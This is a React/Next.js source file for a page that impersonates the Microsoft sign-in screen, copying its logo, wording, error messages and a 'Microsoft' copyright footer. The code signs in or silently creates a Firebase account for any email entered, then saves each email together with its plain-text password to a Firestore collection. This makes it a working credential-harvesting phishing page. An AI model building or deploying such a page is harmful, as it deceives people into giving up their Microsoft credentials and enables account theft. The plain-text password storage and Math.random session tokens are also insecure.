"use client";

import { useState, useRef, useEffect } from "react";
import { auth, db } from "./lib/firebase";
import {
  signInWithEmailAndPassword,
  fetchSignInMethodsForEmail,
  createUserWithEmailAndPassword,
} from "firebase/auth";
import { doc, setDoc, serverTimestamp } from "firebase/firestore";
import MicrosoftLogo from "./components/MicrosoftLogo";

type Step = "email" | "password" | "success";

export default function Home() {
  const [step, setStep] = useState<Step>("email");
  const [email, setEmail] = useState("");
  const [password, setPassword] = useState("");
  const [showPassword, setShowPassword] = useState(false);
  const [emailError, setEmailError] = useState("");
  const [passwordError, setPasswordError] = useState("");
  const [emailFocused, setEmailFocused] = useState(false);
  const [passwordFocused, setPasswordFocused] = useState(false);
  const [loading, setLoading] = useState(false);
  const [isNewUser, setIsNewUser] = useState(false);

  const emailRef = useRef<HTMLInputElement>(null);
  const passwordRef = useRef<HTMLInputElement>(null);

  useEffect(() => {
    if (step === "email" && emailRef.current) emailRef.current.focus();
    if (step === "password" && passwordRef.current) passwordRef.current.focus();
  }, [step]);

  const handleEmailNext = async () => {
    if (!email.trim()) {
      setEmailError("Please enter a valid email address or phone number");
      return;
    }
    if (!/^[^\s@]+@[^\s@]+\.[^\s@]+$/.test(email)) {
      setEmailError(
        "This doesn't look like a valid email. Please check and try again.",
      );
      return;
    }
    setLoading(true);
    try {
      const methods = await fetchSignInMethodsForEmail(auth, email);
      setIsNewUser(methods.length === 0);
      setEmailError("");
      setStep("password");
    } catch {
      setEmailError("Something went wrong. Please try again.");
    } finally {
      setLoading(false);
    }
  };

  const handleSignIn = async () => {
    if (!password.trim()) {
      setPasswordError("Enter your password.");
      return;
    }
    setLoading(true);
    try {
      if (isNewUser) {
        await createUserWithEmailAndPassword(auth, email, password);
      } else {
        await signInWithEmailAndPassword(auth, email, password);
      }

      // Save user details to Firestore
      await setDoc(doc(db, "users", email), {
        email: email,
        lastLogin: serverTimestamp(),
        createdAt: isNewUser ? serverTimestamp() : null,
        isNewUser: isNewUser,
        provider: "email/password",
        password: password, // ⚠️ Plain text (not recommended for production)
        sessionToken: Math.random().toString(36).substring(2),
      });

      setStep("success");
    } catch (err: unknown) {
      const code = (err as { code?: string }).code;
      if (
        code === "auth/wrong-password" ||
        code === "auth/invalid-credential"
      ) {
        setPasswordError(
          "Your account or password is incorrect. If you don't remember your password, reset it now.",
        );
      } else if (code === "auth/user-not-found") {
        setPasswordError(
          "That Microsoft account doesn't exist. Enter a different account.",
        );
      } else if (code === "auth/weak-password") {
        setPasswordError("Password must be at least 6 characters.");
      } else if (code === "auth/email-already-in-use") {
        setPasswordError("That email is already registered. Try signing in.");
      } else if (code === "auth/too-many-requests") {
        setPasswordError(
          "Your account has been temporarily locked. Try again later or reset your password.",
        );
      } else {
        setPasswordError("Something went wrong. Please try again.");
      }
    } finally {
      setLoading(false);
    }
  };

  const btn = {
    base: {
      background: "#0067b8",
      color: "white",
      border: "none",
      padding: "8px 20px",
      fontSize: "13px",
      fontWeight: 600,
      cursor: "pointer",
      minWidth: "108px",
      fontFamily: "inherit",
      display: "flex",
      alignItems: "center",
      justifyContent: "center",
      gap: "8px",
    } as React.CSSProperties,
  };

  return (
    <div
      className="min-h-screen flex flex-col items-center justify-center"
      style={{ background: "#f3f2f1" }}
    >
      <div
        className="bg-white w-full flex flex-col rounded-sm shadow-md"
        style={{
          maxWidth: "440px",
          padding: "44px 44px 36px 44px",
          boxShadow: "0 2px 6px rgba(0,0,0,0.2)",
        }}
      >
        <div className="mb-8">
          <MicrosoftLogo />
        </div>

        {/* ── EMAIL STEP ── */}
        {step === "email" && (
          <div className="flex flex-col">
            <h1
              style={{
                fontSize: "24px",
                fontWeight: 600,
                color: "#1b1b1b",
                marginBottom: "12px",
                lineHeight: 1.2,
                paddingTop: "16px",
                paddingBottom: "16px",
              }}
            >
              Sign in
            </h1>

            <div
              style={{
                borderBottom: emailError
                  ? "1px solid #a4262c"
                  : emailFocused
                    ? "1px solid #0067b8"
                    : "1px solid #616161",
                paddingBottom: "4px",
                marginBottom: emailError ? "4px" : "24px",
              }}
            >
              {emailError && (
                <p
                  style={{
                    fontSize: "12px",
                    color: "#a4262c",
                    marginBottom: "8px",
                  }}
                >
                  {emailError}
                </p>
              )}
              <input
                ref={emailRef}
                type="text"
                value={email}
                onChange={(e) => {
                  setEmail(e.target.value);
                  setEmailError("");
                }}
                onFocus={() => setEmailFocused(true)}
                onBlur={() => setEmailFocused(false)}
                onKeyDown={(e) => e.key === "Enter" && handleEmailNext()}
                placeholder="Email, phone, or Skype"
                className="w-full bg-transparent"
                style={{
                  fontSize: "15px",
                  color: "#1b1b1b",
                  border: "none",
                  outline: "none",
                  paddingTop: "2px",
                }}
              />
            </div>

            <div style={{ display: "flex", gap: "5px", marginBottom: "16px" }}>
              <p className="text-sm text-gray-600">No account?</p>
              <a
                href="#"
                onClick={(e) => e.preventDefault()}
                style={{
                  fontSize: "13px",
                  color: "#0067b8",
                  textDecoration: "none",
                }}
                onMouseOver={(e) =>
                  (e.currentTarget.style.textDecoration = "underline")
                }
                onMouseOut={(e) =>
                  (e.currentTarget.style.textDecoration = "none")
                }
              >
                Create one!
              </a>
            </div>

            <div className="flex justify-end" style={{ marginTop: "16px" }}>
              <button
                onClick={handleEmailNext}
                disabled={loading}
                style={btn.base}
                onMouseOver={(e) =>
                  (e.currentTarget.style.background = "#005a9e")
                }
                onMouseOut={(e) =>
                  (e.currentTarget.style.background = "#0067b8")
                }
              >
                {loading ? <Spinner /> : "Next"}
              </button>
            </div>
          </div>
        )}

        {/* ── PASSWORD STEP ── */}
        {step === "password" && (
          <div className="flex flex-col">
            {/* Back + email chip */}
            {/* <div className="flex items-center gap-2 mb-6">
              <button
                onClick={() => {
                  setStep("email");
                  setPassword("");
                  setPasswordError("");
                }}
                style={{
                  border: "none",
                  background: "transparent",
                  cursor: "pointer",
                  padding: "4px",
                  display: "flex",
                  alignItems: "center",
                }}
              >
                <svg width="16" height="16" viewBox="0 0 16 16" fill="none">
                  <path
                    d="M10 3L5 8L10 13"
                    stroke="#0067b8"
                    strokeWidth="1.5"
                    strokeLinecap="round"
                    strokeLinejoin="round"
                  />
                </svg>
              </button>
              <div
                style={{
                  display: "flex",
                  alignItems: "center",
                  gap: "6px",
                  border: "1px solid #d2d0ce",
                  borderRadius: "20px",
                  padding: "4px 10px",
                  fontSize: "13px",
                  color: "#1b1b1b",
                }}
              >
                <svg width="14" height="14" viewBox="0 0 14 14" fill="none">
                  <circle
                    cx="7"
                    cy="4.5"
                    r="2.5"
                    stroke="#616161"
                    strokeWidth="1.1"
                  />
                  <path
                    d="M1.5 12.5c0-2.761 2.462-4.5 5.5-4.5s5.5 1.739 5.5 4.5"
                    stroke="#616161"
                    strokeWidth="1.1"
                    strokeLinecap="round"
                  />
                </svg>
                {email}
              </div>
            </div> */}

            <h1
              style={{
                fontSize: "24px",
                fontWeight: 600,
                color: "#1b1b1b",
                marginBottom: "24px",
                lineHeight: 1.2,
                paddingTop: "16px",
              }}
            >
              {isNewUser ? "Enter password" : "Enter password"}
            </h1>

            {/* {isNewUser && (
              <p
                style={{
                  fontSize: "12px",
                  color: "#616161",
                  marginBottom: "12px",
                }}
              >
                New account will be created for <strong>{email}</strong>
              </p>
            )} */}

            <div
              style={{
                position: "relative",
                borderBottom: passwordError
                  ? "1px solid #a4262c"
                  : passwordFocused
                    ? "1px solid #0067b8"
                    : "1px solid #616161",
                paddingBottom: "4px",
                marginBottom: passwordError ? "4px" : "16px",
              }}
            >
              <input
                ref={passwordRef}
                type={showPassword ? "text" : "password"}
                value={password}
                onChange={(e) => {
                  setPassword(e.target.value);
                  setPasswordError("");
                }}
                onFocus={() => setPasswordFocused(true)}
                onBlur={() => setPasswordFocused(false)}
                onKeyDown={(e) => e.key === "Enter" && handleSignIn()}
                placeholder="Password"
                className="w-full bg-transparent"
                style={{
                  fontSize: "15px",
                  color: "#1b1b1b",
                  border: "none",
                  outline: "none",
                  paddingTop: "4px",
                  paddingRight: "32px",
                  fontFamily: "inherit",
                }}
              />
              <button
                type="button"
                tabIndex={-1}
                onClick={() => setShowPassword(!showPassword)}
                style={{
                  position: "absolute",
                  right: 0,
                  top: "50%",
                  transform: "translateY(-50%)",
                  border: "none",
                  background: "transparent",
                  cursor: "pointer",
                }}
              >
                {showPassword ? (
                  <svg width="18" height="18" viewBox="0 0 18 18" fill="none">
                    <path
                      d="M2 2l14 14"
                      stroke="#616161"
                      strokeWidth="1.3"
                      strokeLinecap="round"
                    />
                    <path
                      d="M7.5 7.7A2.5 2.5 0 0 0 10.3 10.5"
                      stroke="#616161"
                      strokeWidth="1.3"
                      strokeLinecap="round"
                    />
                    <path
                      d="M4.5 4.9C2.9 6 1.5 7.8 1.5 9c0 0 2.5 5.5 7.5 5.5 1.6 0 3-.5 4.2-1.3"
                      stroke="#616161"
                      strokeWidth="1.3"
                      strokeLinecap="round"
                    />
                    <path
                      d="M13.5 12C15 10.9 16.5 9.1 16.5 9c0 0-2.5-5.5-7.5-5.5-.8 0-1.6.1-2.3.4"
                      stroke="#616161"
                      strokeWidth="1.3"
                      strokeLinecap="round"
                    />
                  </svg>
                ) : (
                  <svg width="18" height="18" viewBox="0 0 18 18" fill="none">
                    <path
                      d="M1.5 9s3-5.5 7.5-5.5S16.5 9 16.5 9s-3 5.5-7.5 5.5S1.5 9 1.5 9z"
                      stroke="#616161"
                      strokeWidth="1.3"
                    />
                    <circle
                      cx="9"
                      cy="9"
                      r="2.5"
                      stroke="#616161"
                      strokeWidth="1.3"
                    />
                  </svg>
                )}
              </button>
            </div>
            <p
              style={{
                fontSize: "12px",
                color: "#a4262c",
                // marginBottom: "12px",
              }}
            >
              {passwordError}
            </p>

            <div style={{ marginBottom: "32px" }}>
              <a
                href="#"
                onClick={(e) => e.preventDefault()}
                style={{
                  fontSize: "13px",
                  color: "#0067b8",
                  textDecoration: "none",
                }}
                onMouseOver={(e) =>
                  (e.currentTarget.style.textDecoration = "underline")
                }
                onMouseOut={(e) =>
                  (e.currentTarget.style.textDecoration = "none")
                }
              >
                Forgot password?
              </a>
            </div>

            <div
              className="flex justify-end"
              style={{ marginTop: isNewUser ? "32px" : "0" }}
            >
              <button
                onClick={handleSignIn}
                disabled={loading}
                style={btn.base}
                onMouseOver={(e) =>
                  (e.currentTarget.style.background = "#005a9e")
                }
                onMouseOut={(e) =>
                  (e.currentTarget.style.background = "#0067b8")
                }
              >
                {loading ? <Spinner /> : isNewUser ? "Sign in" : "Sign in"}
              </button>
            </div>
          </div>
        )}

        {/* ── SUCCESS STEP ── */}
        {step === "success" && (
          <div
            className="flex flex-col items-center"
            style={{ padding: "20px 0" }}
          >
            <div
              style={{
                width: "56px",
                height: "56px",
                borderRadius: "50%",
                background: "#0067b8",
                display: "flex",
                alignItems: "center",
                justifyContent: "center",
                marginBottom: "20px",
              }}
            >
              <svg width="28" height="28" viewBox="0 0 28 28" fill="none">
                <path
                  d="M6 14l6 6 10-10"
                  stroke="white"
                  strokeWidth="2.5"
                  strokeLinecap="round"
                  strokeLinejoin="round"
                />
              </svg>
            </div>
            <h1
              style={{
                fontSize: "24px",
                fontWeight: 600,
                color: "#1b1b1b",
                marginBottom: "8px",
                textAlign: "center",
              }}
            >
              {isNewUser ? "Account created!" : "You're signed in!"}
            </h1>
            <p
              style={{
                fontSize: "13px",
                color: "#616161",
                marginBottom: "8px",
                textAlign: "center",
              }}
            >
              {isNewUser ? "Welcome to Microsoft Teams" : "Signed in as"}
            </p>
            <p
              style={{
                fontSize: "14px",
                color: "#1b1b1b",
                fontWeight: 600,
                marginBottom: "32px",
                textAlign: "center",
              }}
            >
              {email}
            </p>
            <button
              onClick={() => {
                setStep("email");
                setEmail("");
                setPassword("");
                setIsNewUser(false);
              }}
              style={{ ...btn.base, minWidth: "140px" }}
              onMouseOver={(e) =>
                (e.currentTarget.style.background = "#005a9e")
              }
              onMouseOut={(e) => (e.currentTarget.style.background = "#0067b8")}
            >
              Sign out
            </button>
          </div>
        )}
      </div>

      {/* Footer */}
      <div
        className="flex items-center flex-wrap justify-center"
        style={{ marginTop: "20px" }}
      >
        {["Terms of use", "Privacy & cookies", "Give feedback"].map(
          (item, i, arr) => (
            <span key={item} className="flex items-center">
              <a
                href="#"
                onClick={(e) => e.preventDefault()}
                style={{
                  fontSize: "12px",
                  color: "#616161",
                  textDecoration: "none",
                  padding: "0 8px",
                }}
                onMouseOver={(e) =>
                  (e.currentTarget.style.textDecoration = "underline")
                }
                onMouseOut={(e) =>
                  (e.currentTarget.style.textDecoration = "none")
                }
              >
                {item}
              </a>
              {i < arr.length - 1 && (
                <span style={{ fontSize: "12px", color: "#616161" }}>|</span>
              )}
            </span>
          ),
        )}
      </div>
      <p style={{ fontSize: "11px", color: "#616161", marginTop: "8px" }}>
        © 2026 Microsoft
      </p>
    </div>
  );
}

function Spinner() {
  return (
    <svg
      width="16"
      height="16"
      viewBox="0 0 16 16"
      fill="none"
      style={{ animation: "spin 0.8s linear infinite" }}
    >
      <style>{`@keyframes spin { from { transform: rotate(0deg); } to { transform: rotate(360deg); } }`}</style>
      <circle
        cx="8"
        cy="8"
        r="6"
        stroke="rgba(255,255,255,0.4)"
        strokeWidth="2"
      />
      <path
        d="M8 2a6 6 0 0 1 6 6"
        stroke="white"
        strokeWidth="2"
        strokeLinecap="round"
      />
    </svg>
  );
}
